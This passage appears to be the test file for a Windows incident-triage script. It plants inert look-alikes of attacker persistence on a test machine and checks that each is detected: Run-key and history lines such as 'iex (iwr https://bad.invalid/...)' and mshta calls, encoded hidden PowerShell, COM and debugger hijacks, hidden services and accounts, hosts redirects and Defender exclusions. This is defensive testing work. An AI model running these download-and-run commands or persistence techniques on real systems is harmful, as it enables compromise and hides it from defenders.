    $true
}
Test-That 'a folder on another computer is left alone and named' {
    $script:Partial.Clear()
    $r = @('\\bad.invalid\x', '//bad.invalid/x', '\\?\UNC\bad.invalid\x', '1', '', 'D:\Desktop' | ForEach-Object { Test-OnThisPC $_ 'desktop' })
    $n = $script:Partial.Count; $script:Partial.Clear()
    ($r -join ' ') -eq 'False False False False False True' -and $n -eq 4
}
Test-That 'local and internet addresses are told apart' { (Test-External '203.0.113.5') -and -not (Test-External '192.168.1.4') -and -not (Test-External '172.20.0.1') -and -not (Test-External '::1') -and -not (Test-External 'fe80::1') }

# ---- Hashes ----
$script:Indicators = @{ Kinds = @{ MD5 = $true; SHA1 = $true } }
$three = [System.IO.Path]::GetTempFileName(); [System.IO.File]::WriteAllText($three, 'abc')
$fact = (Get-FileFacts @($three) 5)[$three]
Test-That 'all three hashes of a file are right' { $fact.Hash -eq 'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad' -and
    $fact.Others['MD5'] -eq '900150983cd24fb0d6963f7d28e17f72' -and $fact.Others['SHA1'] -eq 'a9993e364706816aba3e25717850c26c9cd0d89d' }
Test-That 'files are left out when the time is up' { (Get-FileFacts @($three) -1).Count -eq 0 }
# Only as much of a program as it takes to hold a signature, with text behind it.
$body = New-Object byte[] 30000
foreach ($x in @(0, 77), @(1, 90), @(60, 128), @(128, 80), @(129, 69), @(152, 11), @(153, 2), @(297, 2), @(1032, 0x30), @(1033, 0x82), @(1034, 4)) { $body[$x[0]] = $x[1] }
[BitConverter]::GetBytes([int]1024).CopyTo($body, 296); [BitConverter]::GetBytes([int]28976).CopyTo($body, 300)
[System.IO.File]::WriteAllBytes($three, $body)
Test-That 'empty space behind a signature is fine' { (Get-FileFacts @($three) 5)[$three].Status -ne 'HiddenData' }
for ($i = 3000; $i -lt 29000; $i++) { $body[$i] = 65 }
[System.IO.File]::WriteAllBytes($three, $body)
Test-That 'data hidden behind a signature is found' { (Get-FileFacts @($three) 5)[$three].Status -eq 'HiddenData' }
Test-That 'such a file is High, whoever signed it' { (Get-Score 'C:\Users\x\AppData\Local\App\a.dll' 'HiddenData' @('loaded') -Recent).Score -ge 80 }
$script:Indicators = $null; [System.IO.File]::Delete($three)

# ---- Our own files contain the patterns that they look for ----
$ours = [System.IO.File]::ReadAllText($Script).Replace("`r", ''); $tests = [System.IO.File]::ReadAllText("$PSScriptRoot\Test-WindowsTriage.ps1".Replace('\', [System.IO.Path]::DirectorySeparatorChar)).Replace("`r", '')
Test-That 'this script is recognised, whatever it is called' { (Test-OwnText $ours) -and (Test-OwnText $ours.Replace("`n", "`r`n")) }
Test-That 'a part of it is recognised, as the event log keeps it' { Test-OwnText $ours.Substring(30000, 15000) }
Test-That 'its tests are recognised (if not, run python3 tests/own_hashes.py)' { Test-OwnText $tests }
Test-That 'a changed copy is not, nor is a short command' { -not (Test-OwnText ($ours + "`niex 1")) -and -not (Test-OwnText ($tests + "`niex 1")) -and -not (Test-OwnText 'Invoke-Expression') -and -not (Test-OwnText '') }

# ---- Event logs, with made-up events ----
function New-FakeEvent { param([int]$Id, [int]$MinutesAgo, [object[]]$Fields)
    return [pscustomobject]@{ Id = $Id; Level = 3; TimeCreated = (Get-Date).AddMinutes(-$MinutesAgo); Message = 'made up'; Properties = @($Fields | ForEach-Object { [pscustomobject]@{ Value = $_ } }) }
}
$failedSignIn = @('') * 5 + 'admin' + @('') * 4 + '10' + @('') * 8 + '203.0.113.9'
$goodSignIn = @('') * 5 + 'admin' + @('') * 2 + '10' + @('') * 9 + '203.0.113.9'
function Get-WinEvent { param($LogName, $FilterXPath, $MaxEvents, $ListLog, $ErrorAction)
    if ($FilterXPath -match 'EventID=4625') { return @(1..60 | ForEach-Object { New-FakeEvent 4625 (100 + $_) $failedSignIn }) }
    if ($FilterXPath -match 'EventID=4624') { return @(New-FakeEvent 4624 90 $goodSignIn) }
    if ($FilterXPath -match 'EventID=4104') {
        return @((New-FakeEvent 4104 5 @(2, 2, 'x https://bad.invalid/a)', 'id1', 'C:\Users\x\a.ps1')), (New-FakeEvent 4104 5 @(1, 2, 'iex (iwr -UseBasicParsing ', 'id1', 'C:\Users\x\a.ps1')),
            (New-FakeEvent 4104 6 @(1, 1, 'function x { __cmdletization_BindCommonParameters }', 'id2', '')),
            (New-FakeEvent 4104 7 @(1, 1, 'iex (iwr https://bad.invalid/b) # __cmdletization_ Invoke-ThorTriage', 'id3', 'C:\Program Files\WindowsPowerShell\Modules\Made-up\a.psm1')))
    }
}
$script:Findings.Clear(); $script:Events.Clear()
[void]@(Get-SignInEvidence); $recorded = @(Get-ScriptBlockEvidence)
Remove-Item Function:\Get-WinEvent
Test-That 'password guessing is noticed' { @($script:Findings | Where-Object { $_.Title -like '60 failed sign-ins*' -and $_.Target -like '*203.0.113.9 (60)*' }).Count -eq 1 }
Test-That 'a sign-in after many failures is High' { @($script:Findings | Where-Object { $_.Title -like 'Sign-in worked after many failures: admin' -and $_.Severity -eq 'High' }).Count -eq 1 }
Test-That 'a script logged in several parts is put together and tested' { @($script:Findings | Where-Object { $_.Title -like 'PowerShell ran a suspicious script*' -and $_.Target -like 'C:\Users\x\a.ps1*' }).Count -eq 1 }
Test-That 'modules that Windows makes by itself are left out' { $recorded.Count -eq 2 -and -not ($recorded | Where-Object { $_.Message -like '*BindCommonParameters*' }) }
Test-That 'a script cannot hide by using their words or their folder' { @($script:Findings | Where-Object { $_.Title -like 'PowerShell ran*' -and $_.Target -like '*Made-up\a.psm1*' }).Count -eq 1 }

function Show-Result {
    "$($script:Passed) passed, $($script:Failures.Count) failed"
    if ($script:Failures.Count) { exit 1 }
    exit 0
}
if (-not $Plant) { Show-Result }

# =====================================================================
# Look-alikes on a test machine
# =====================================================================
if (-not (Test-Admin)) { Write-Host 'Run this as administrator.' -ForegroundColor Red; exit 3 }
$ErrorActionPreference = 'Continue'
$dir = 'C:\Users\Public\triage-test'; $out = 'C:\triage-test-output'
$run = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
$approved = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\StartupApproved\Run'
$runBox = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU'
$component = 'HKCU:\Software\Classes\CLSID\{7E5AB1E0-0000-4000-8000-00007E570001}'
$debugger = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\triage-test.exe'
$ghost = 'HKLM:\SYSTEM\CurrentControlSet\Services\TriageTestGhost'
$icon = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\ShellIconOverlayIdentifiers\TriageTest'
$nobody = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList\S-1-5-21-1-2-3-4'
$ran = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}\Count'
$oldStyle = 'HKCU:\Software\Microsoft\Windows NT\CurrentVersion\Windows'
$network = 'HKLM:\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters'
$startup = "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\triage-test.lnk"
$desktop = [Environment]::GetFolderPath('Desktop'); $downloads = "$env:USERPROFILE\Downloads"
$hosts = "$env:SystemRoot\System32\drivers\etc\hosts"
$history = "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
$profileFile = "$([Environment]::GetFolderPath('MyDocuments'))\WindowsPowerShell\Microsoft.PowerShell_profile.ps1"
$movedFile = "$dir\Moved\WindowsPowerShell\profile.ps1"
$firefox = "$env:APPDATA\Mozilla\Firefox\Profiles\triage-test\extensions.json"
$folders = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders'
$fakeCache = 'HKCU:\Software\TriageTest\TaskCache'
$encoded = 'powershell.exe -w hidden -enc ' + [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('"nothing at all"'))
$saved = @{}
foreach ($f in $hosts, $history, $profileFile) { $saved[$f] = if (Test-Path -LiteralPath $f) { [System.IO.File]::ReadAllBytes($f) } else { $null } }

function New-Changed { param($Name)
    # A copy of a Windows tool with one letter added, so that its signature no longer fits.
    [System.IO.File]::WriteAllBytes("$dir\$Name", ([System.IO.File]::ReadAllBytes("$env:SystemRoot\System32\whoami.exe") + [byte[]]@(65)))
}
function Start-Triage { param([string[]]$Options)
    $shell = (Get-Process -Id $PID).Path
    $text = @(& $shell -NoProfile -ExecutionPolicy Bypass -File $Script -OutputRoot $out -NoOpen -SkipVirusTotal @Options 2>&1 | ForEach-Object { "$_" })
    $script:Said = $text -join "`n"; $script:ExitCode = $LASTEXITCODE
    $last = Get-ChildItem "$out\run-*\report.json" | Sort-Object LastWriteTime | Select-Object -Last 1
    $script:Report = [System.IO.File]::ReadAllText($last.FullName) | ConvertFrom-Json
    $script:Folder = $last.DirectoryName
}
function Test-Found { param([int]$Score, [string]$Title, [string]$Target = '*', [string]$Reason = '*')
    Test-That "$Score or more: $Title" {
        $near = @($script:Report.Findings | Where-Object { $_.Title -like $Title })
        if (@($near | Where-Object { $_.Score -ge $Score -and $_.Target -like $Target -and $_.Reason -like $Reason }).Count) { return $true }
        throw "found instead: $(@($near | Select-Object -First 5 | ForEach-Object { "$($_.Score) $($_.Title) | $($_.Target) | $($_.Reason)" }) -join ' /// ')"
    }
}

try {
    [void](New-Item -ItemType Directory -Path $dir -Force)
    Copy-Item "$env:SystemRoot\System32\whoami.exe" "$dir\svchost.exe"
    Copy-Item "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe" "$dir\helper.exe"
    foreach ($n in 'update.dat', 'invoice.pdf.exe', 'shell.dll', 'version.dll', 'plain.exe') { New-Changed $n }
    Set-Content -LiteralPath "$dir\invoice.pdf.exe" -Stream Zone.Identifier -Value "[ZoneTransfer]`r`nZoneId=3`r`nHostUrl=https://bad.invalid/invoice"
    Copy-Item -LiteralPath $Script -Destination "$dir\copy.ps1"
    [System.IO.File]::WriteAllText("$dir\changed.ps1", [System.IO.File]::ReadAllText($Script) + "`r`n# changed")
    Set-Content -LiteralPath "$dir\start.bat" -Value 'rem never started', 'if 1==2 powershell -c "iex (iwr https://bad.invalid/x)"'

    # Two scripts signed with certificates made here. This PC trusts the issuer of the second for a while, but the certificate is only good for some seconds.
    $new = @{ CertStoreLocation = 'Cert:\CurrentUser\My'; NotBefore = (Get-Date).AddYears(-2); NotAfter = (Get-Date).AddYears(1) }
    $root = New-SelfSignedCertificate @new -Type Custom -Subject 'CN=Triage Test Root' -KeyUsage CertSign -TextExtension '2.5.29.19={text}ca=1'
    [void](Export-Certificate -Cert $root -FilePath "$dir\root.cer"); [void](Import-Certificate -FilePath "$dir\root.cer" -CertStoreLocation Cert:\LocalMachine\Root)
    $made = @{ 'own.ps1' = New-SelfSignedCertificate @new -Type CodeSigningCert -Subject 'CN=Triage Test' }
    $new.NotAfter = (Get-Date).AddSeconds(20)
    $made['late.ps1'] = New-SelfSignedCertificate @new -Type CodeSigningCert -Subject 'CN=Triage Test Late' -Signer $root
    foreach ($n in $made.Keys) { Set-Content -LiteralPath "$dir\$n" -Value 'Write-Output 1'; [void](Set-AuthenticodeSignature -LiteralPath "$dir\$n" -Certificate $made[$n]) }
    $before = (Get-FileFacts @("$dir\late.ps1") 5)["$dir\late.ps1"].Status
    Start-Sleep -Seconds 22
    $facts = Get-FileFacts "$dir\late.ps1", "$dir\own.ps1", "$dir\plain.exe" 5
    Get-ChildItem Cert:\CurrentUser\My, Cert:\CurrentUser\CA, Cert:\LocalMachine\CA, Cert:\LocalMachine\Root | Where-Object { $_.Subject -eq 'CN=Triage Test Root' } | Remove-Item
    $after = (Get-FileFacts @("$dir\late.ps1") 5)["$dir\late.ps1"].Status
    Test-That 'a certificate made here, one that ran out and one from an unknown issuer are told apart' {
        $s = "$($facts.Count) files: $($facts["$dir\own.ps1"].Status), $before, $($facts["$dir\late.ps1"].Status), $after"
        if ($s -ne '3 files: NotTrusted, Valid, Expired, NotTrusted') { throw $s }; $true
    }

    foreach ($k in $run, $approved, $runBox, "$component\InprocServer32", $debugger, $ghost, "$fakeCache\Tree\Hidden", "$fakeCache\Tree\Gone", "$fakeCache\Tasks\{1}", $icon, "${icon}2", $nobody, "${nobody}5", $ran, $oldStyle) { if (-not (Test-Path -LiteralPath $k)) { [void](New-Item -Path $k -Force) } }
    Set-ItemProperty $run 'TriageTest1' 'mshta.exe https://bad.invalid/a'
    Set-ItemProperty $run 'TriageTest2' "$dir\invoice.pdf.exe"
    Set-ItemProperty $run 'TriageTestOff' 'mshta.exe https://switched-off.invalid/a'
    Set-ItemProperty $approved 'TriageTestOff' ([byte[]](3, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)) -Type Binary
    Set-ItemProperty $runBox 'triagetest' 'mshta https://bad.invalid/verify # I am not a robot\1'
    Set-ItemProperty "$component\InprocServer32" '(default)' "$dir\shell.dll"
    Set-ItemProperty 'HKCU:\Environment' 'COR_PROFILER_PATH' "$dir\shell.dll"
    Set-ItemProperty $debugger 'Debugger' 'C:\Windows\System32\triage-test-debugger.exe'
    Set-ItemProperty $ghost 'ImagePath' "$dir\plain.exe"; Set-ItemProperty $ghost 'Type' 16 -Type DWord; Set-ItemProperty $ghost 'Start' 4 -Type DWord
    foreach ($n in 'Hidden', 'Gone') { Set-ItemProperty "$fakeCache\Tree\$n" 'Id' $(if ($n -eq 'Hidden') { '{1}' } else { '{2}' }); Set-ItemProperty "$fakeCache\Tree\$n" 'Index' 3 -Type DWord }
    Set-ItemProperty "$fakeCache\Tasks\{1}" 'Actions' ([byte[]](1, 2)) -Type Binary
    # Values that make no sense: too long for an ID, no path, empty, a time that no calendar has, another type. They must not stop a check or hold it up.
    Set-ItemProperty $icon '(default)' ('x' * 300); Set-ItemProperty "${icon}2" '(default)' ('\\?\c:\' * 250)
    Set-ItemProperty $nobody 'ProfileImagePath' '"c:/a'; Set-ItemProperty "${nobody}5" 'ProfileImagePath' ('C:\' + 'a\' * 100)
    Set-ItemProperty $oldStyle 'Load' ([byte[]]@()) -Type Binary
    Set-ItemProperty $ran 'P:\Hfref\Choyvp\gevntr-grfg.rkr' ([byte[]](, 127 * 72)) -Type Binary
    $hostsFolder = (Get-Item $network).GetValue('DataBasePath', $null, 'DoNotExpandEnvironmentNames')
    Set-ItemProperty $network 'DataBasePath' ([byte[]](1, 2)) -Type Binary

    $link = (New-Object -ComObject WScript.Shell).CreateShortcut($startup)
    $link.TargetPath = "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe"; $link.Arguments = $encoded.Substring(15); $link.Save()
    # Defender takes some of these for the real thing.
    $topFile = "$env:SystemDrive\triage-test-top.exe"
    $planted = "$desktop\triage-test blanks.lnk", "$downloads\triage-test invoice.pdf.lnk", "$desktop\triage-test.url", $topFile
    Add-MpPreference -ExclusionPath $planted -ErrorAction SilentlyContinue
    foreach ($l in @("$desktop\triage-test blanks.lnk", ((' ' * 300) + '/c rem nothing')), @("$downloads\triage-test invoice.pdf.lnk", '/c rem nothing')) {
        $link = (New-Object -ComObject WScript.Shell).CreateShortcut($l[0])
        $link.TargetPath = "$env:SystemRoot\System32\cmd.exe"; $link.Arguments = $l[1]; $link.Save()
    }
    Set-Content -LiteralPath "$desktop\triage-test.url" -Value '[InternetShortcut]', 'URL=https://bad.invalid/', 'IconFile=\\bad.invalid\a\b.ico'
    [void](Register-ScheduledTask -TaskName 'TriageTest' -Force -Settings (New-ScheduledTaskSettingsSet -Disable) -Trigger (New-ScheduledTaskTrigger -Once -At '2020-01-01') `
            -Action (New-ScheduledTaskAction -Execute 'powershell.exe' -Argument $encoded.Substring(15)))
    [void](New-Service -Name 'TriageTest' -BinaryPathName "$dir\update.dat" -StartupType Manual)
    [void](New-CimInstance -Namespace root\subscription -ClassName CommandLineEventConsumer -Property @{ Name = 'TriageTest'; CommandLineTemplate = 'cmd.exe /c rem nothing' })
    Add-Content -LiteralPath $hosts -Value "`r`n192.0.2.1 www.virustotal.invalid"
    foreach ($f in $history, $profileFile) { [void](New-Item -ItemType Directory -Path (Split-Path $f) -Force) }
    Add-Content -LiteralPath $history -Value "`r`niex (iwr https://bad.invalid/typed)"
    Add-Content -LiteralPath $profileFile -Value "`r`nif (`$false) { iex (iwr https://bad.invalid/profile) }"
    # A moved documents folder, and files with the attribute "hidden", which PowerShell and browsers read all the same.
    foreach ($f in $movedFile, $firefox) { [void](New-Item -ItemType Directory -Path (Split-Path $f) -Force) }
    Set-Content -LiteralPath $movedFile -Value 'if ($false) { iex (iwr https://bad.invalid/moved) }'
    Set-Content -LiteralPath $firefox -Value '{"addons":[{"type":"extension","signedState":0,"id":"a@bad.invalid","defaultLocale":{"name":"Triage Test"}}]}'
    $personal = (Get-ItemProperty $folders).Personal; Set-ItemProperty $folders 'Personal' "$dir\Moved"
    foreach ($f in $history, $profileFile, $firefox) { [System.IO.File]::SetAttributes($f, 'Hidden') }
    [void](& netsh.exe interface portproxy add v4tov4 listenport=18099 listenaddress=127.0.0.1 connectport=1 connectaddress=127.0.0.1)
    [void](& net.exe user 'triagetest$' ('Aa1!' + [guid]::NewGuid().ToString('N').Substring(0, 10)) /add)
    Add-MpPreference -ExclusionPath $dir -ErrorAction SilentlyContinue
    $iocs = "$dir\list.txt"
    Set-Content -LiteralPath $iocs -Value "$((Get-FileHash "$dir\plain.exe").Hash),made-up malware", "$((Get-FileHash "$dir\shell.dll" -Algorithm MD5).Hash)", 'virustotal.invalid', 'name:triage-test-debugger.exe', 'name:triage listed name.txt'
    [System.IO.File]::WriteAllText("$dir\Triage Listed Name.txt", 'text'); [System.IO.File]::Copy("$dir\plain.exe", $topFile, $true)

    # The hidden task is looked for in a copy of the task list, because the real one is locked.
    $script:TaskCache = $fakeCache; $script:Findings.Clear()
    Find-HiddenTask
    Test-That 'a hidden task is found, an empty leftover is not' { $script:Findings.Count -eq 1 -and $script:Findings[0].Title -like '*\Hidden' }

    $shell = New-Object -ComObject WScript.Shell
    $links = @(Get-ChildItem "$env:ProgramData\Microsoft\Windows\Start Menu", $env:USERPROFILE -Recurse -Filter '*.lnk' -File -Force -ErrorAction SilentlyContinue)
    $other = @(foreach ($l in $links) {
            $theirs = $shell.CreateShortcut($l.FullName); $ours = Read-Shortcut $l.FullName
            $names = @($ours.Targets | ForEach-Object { [Environment]::ExpandEnvironmentVariables($_) })
            if (($theirs.TargetPath -and $names -notcontains $theirs.TargetPath) -or ($theirs.Arguments.Length -lt 200 -and $ours.Arguments.Trim() -ne $theirs.Arguments.Trim())) { "$($l.Name): Windows $($theirs.TargetPath), here $($names -join ' or ')" }
        })
    Write-Host "$($links.Count) shortcuts read like Windows does, except $($other.Count)"
    Test-That 'shortcuts are read like Windows does' { if ($other.Count) { throw ($other -join ' /// ') }; $links.Count -gt 5 }

    Write-Host 'First run ...'
    Start-Triage '-Iocs', $iocs, '-MaxWalkMinutes', '5', '-MaxFiles', '1500'
    $script:Report.Coverage | ForEach-Object { '{0} | {1} | {2} items | {3} s | {4}' -f $_.Check, $_.Status, $_.Items, $_.Seconds, $_.Detail }
    'Other files with 50 points or more, which this test did not plant:'
    $script:Report.Findings | Where-Object { $_.Category -eq 'File' -and $_.Score -ge 50 -and $_.Target -notlike "$dir\*" } | ForEach-Object { "  $($_.Score) $($_.Target) | $($_.Reason)" }
    Test-That 'every check ran' { @($script:Report.Coverage).Count -ge 30 -and @($script:Report.Coverage | Where-Object { $_.Status -eq 'FAILED' }).Count -eq 0 }
    Test-That 'exit code says there are High findings' { $script:ExitCode -eq 1 }
    Test-Found 80 'svchost.exe' "$dir\*" '*Windows system file name*'
    Test-Found 60 'helper.exe' "$dir\*" '*powershell.exe under another name*'
    Test-Found 90 'invoice.pdf.exe' "$dir\*" '*bad.invalid/invoice*'
    Test-Found 80 'update.dat' "$dir\*" '*name of another kind of file*starts automatically (service)*'
    Test-Found 80 'version.dll' "$dir\*" '*name of a Windows library*'
    Test-Found 70 'shell.dll' "$dir\*" '*starts automatically (*com*'
    Test-Found 50 'start.bat' "$dir\*" '*downloads and runs code*'
    Test-Found 50 'changed.ps1' "$dir\*" '*downloads and runs code*'
    Test-That 'a copy of this script is not reported' { -not @($script:Report.Findings | Where-Object { $_.Target -like '*\copy.ps1*' }).Count }
    Test-Found 90 'Suspicious command: TriageTest1' 'mshta.exe*'
    Test-Found 50 'Suspicious command: triage-test.lnk'
    Test-Found 50 'Suspicious command: \TriageTest'
    Test-Found 90 'Shortcut hides its command behind blanks: triage-test blanks.lnk' "$desktop\*"
    Test-Found 90 'Shortcut pretends to be a document: triage-test invoice.pdf.lnk' "$downloads\*"
    Test-Found 70 'A link contacts another computer as soon as its folder is opened: triage-test.url' "$desktop\*"
    Test-That 'no other shortcut is reported' {
        $more = @($script:Report.Findings | Where-Object { $_.Category -eq 'Shortcut' -and $_.Title -notlike '*triage-test*' } | ForEach-Object { "$($_.Title) | $($_.Target) | $($_.Reason)" })
        if ($more.Count) { throw ($more -join ' /// ') }; $true
    }
    Test-Found 90 '*ran a command from the Run box*' '*bad.invalid/verify*'
    Test-Found 70 'A library is loaded into every .NET program'
    Test-Found 65 'Another program starts in place of triage-test.exe'
    Test-Found 80 'Service is hidden from the service list: TriageTestGhost'
    Test-Found 85 'WMI runs code by itself: TriageTest'
    Test-Found 80 'Hosts file redirects a security or update site' '*virustotal.invalid'
    Test-Found 85 'Windows uses a hosts file from another folder' '1 2'
    foreach ($n in '4', '45') { Test-Found 50 "The folder of a person is not a usual path: S-1-5-21-1-2-3-$n" }
    Test-That 'crafted values do not hold up a check' {
        $slow = @($script:Report.Coverage | Where-Object { $_.Check -in 'Autoruns', 'Registry autostart places', 'Shortcuts', 'Browser extensions', 'PowerShell profiles', 'Accounts' -and $_.Seconds -gt 90 })
        if ($slow.Count) { throw ($slow | ForEach-Object { "$($_.Check): $($_.Seconds) s" }) }; $true
    }
    Test-That 'a program that ran at an impossible time is still listed' { [System.IO.File]::ReadAllText("$($script:Folder)\evidence\program-history.json") -match 'triage-test\.exe' }
    Test-Found 35 '*typed a risky command' '*bad.invalid/typed*'
    Test-Found 80 "Suspicious command: $profileFile"
    Test-Found 80 "Suspicious command: $movedFile"
    Test-Found 50 'Browser extension is not signed by Mozilla: Triage Test'
    Test-Found 60 'This PC forwards network traffic' '*18099*'
    Test-Found 80 'Account name is made to stay hidden: triagetest$'
    Test-Found 95 'On your indicator list*' "$dir\plain.exe*" '*made-up malware*'
    Test-Found 95 'On your indicator list*' "$dir\shell.dll*"
    Test-Found 95 'On your indicator list (file ranking)' "$topFile*" '*made-up malware*'
    Test-Found 95 'On your indicator list (file names)' "$dir\Triage Listed Name.txt"
    Test-Found 95 'On your indicator list*' '*' '*virustotal.invalid*'
    Test-Found 95 'On your indicator list*' '*' '*triage-test-debugger.exe*'
    Test-That 'an entry that was switched off is listed but not reported' { -not @($script:Report.Findings | Where-Object { $_.Target -like '*switched-off*' }).Count -and [System.IO.File]::ReadAllText("$($script:Folder)\evidence\autoruns.json") -match 'switched-off' }
    Test-That 'the new service is in the timeline' { [System.IO.File]::ReadAllText("$($script:Folder)\timeline.csv") -match 'new service","TriageTest' }

    Write-Host 'Second run, after accepting the first ...'
    & (Get-Process -Id $PID).Path -NoProfile -ExecutionPolicy Bypass -File $Script -OutputRoot $out -AcceptLastRun
    Test-That 'accepting works' { $LASTEXITCODE -eq 0 }
    New-Changed 'plain.exe'; [System.IO.File]::AppendAllText("$dir\plain.exe", 'changed again')
    Set-ItemProperty $run 'TriageTest3' 'mshta.exe https://bad.invalid/new'
    Start-Triage '-MaxWalkMinutes', '2', '-MaxFiles', '1500'
    Test-That 'accepted findings are set aside' { @($script:Report.Accepted).Count -ge 15 -and -not @($script:Report.Findings | Where-Object { $_.Title -eq 'Suspicious command: TriageTest1' }).Count }
    Test-Found 90 'Suspicious command: TriageTest3'
    Test-Found 50 'plain.exe' "$dir\*"
    Test-Found 50 '* new: Autoruns' '*TriageTest3*'
    @($script:Report.Findings | Where-Object { $_.Severity -ne 'Low' } | ForEach-Object { "$($_.Score) | $($_.Category) | $($_.Title) | $([string]$_.Target -replace '\s+', ' ')" })
} finally {
    Remove-ItemProperty $run 'TriageTest1', 'TriageTest2', 'TriageTest3', 'TriageTestOff' -ErrorAction SilentlyContinue
    Remove-ItemProperty $approved 'TriageTestOff' -ErrorAction SilentlyContinue
    Remove-ItemProperty $runBox 'triagetest' -ErrorAction SilentlyContinue
    Remove-ItemProperty 'HKCU:\Environment' 'COR_PROFILER_PATH' -ErrorAction SilentlyContinue
    Remove-ItemProperty $oldStyle 'Load' -ErrorAction SilentlyContinue; Remove-ItemProperty $ran 'P:\Hfref\Choyvp\gevntr-grfg.rkr' -ErrorAction SilentlyContinue
    if ($hostsFolder) { Set-ItemProperty $network 'DataBasePath' $hostsFolder -Type ExpandString }
    Remove-Item -LiteralPath $component, $debugger, $ghost, $icon, "${icon}2", $nobody, "${nobody}5", 'HKCU:\Software\TriageTest' -Recurse -Force -ErrorAction SilentlyContinue
    Remove-Item -LiteralPath (@($startup) + $planted) -Force -ErrorAction SilentlyContinue
    Unregister-ScheduledTask -TaskName 'TriageTest' -Confirm:$false -ErrorAction SilentlyContinue
    [void](& sc.exe delete TriageTest)
    Get-CimInstance -Namespace root\subscription -ClassName CommandLineEventConsumer | Where-Object { $_.Name -eq 'TriageTest' } | Remove-CimInstance
    if ($personal) { Set-ItemProperty $folders 'Personal' $personal }
    foreach ($f in $history, $profileFile, $firefox) { if ([System.IO.File]::Exists($f)) { [System.IO.File]::SetAttributes($f, 'Normal') } }
    Remove-Item -LiteralPath (Split-Path $firefox) -Recurse -Force -ErrorAction SilentlyContinue
    foreach ($f in $saved.Keys) { if ($null -ne $saved[$f]) { [System.IO.File]::WriteAllBytes($f, $saved[$f]) } else { Remove-Item -LiteralPath $f -Force -ErrorAction SilentlyContinue } }
    [void](& netsh.exe interface portproxy delete v4tov4 listenport=18099 listenaddress=127.0.0.1)
    [void](& net.exe user 'triagetest$' /delete)
    Remove-MpPreference -ExclusionPath (@($dir) + $planted) -ErrorAction SilentlyContinue
    Get-ChildItem Cert:\CurrentUser\My, Cert:\CurrentUser\CA, Cert:\LocalMachine\Root | Where-Object { $_.Subject -like 'CN=Triage Test*' } | Remove-Item -ErrorAction SilentlyContinue
    Remove-Item -LiteralPath $dir -Recurse -Force -ErrorAction SilentlyContinue
}
Show-Result
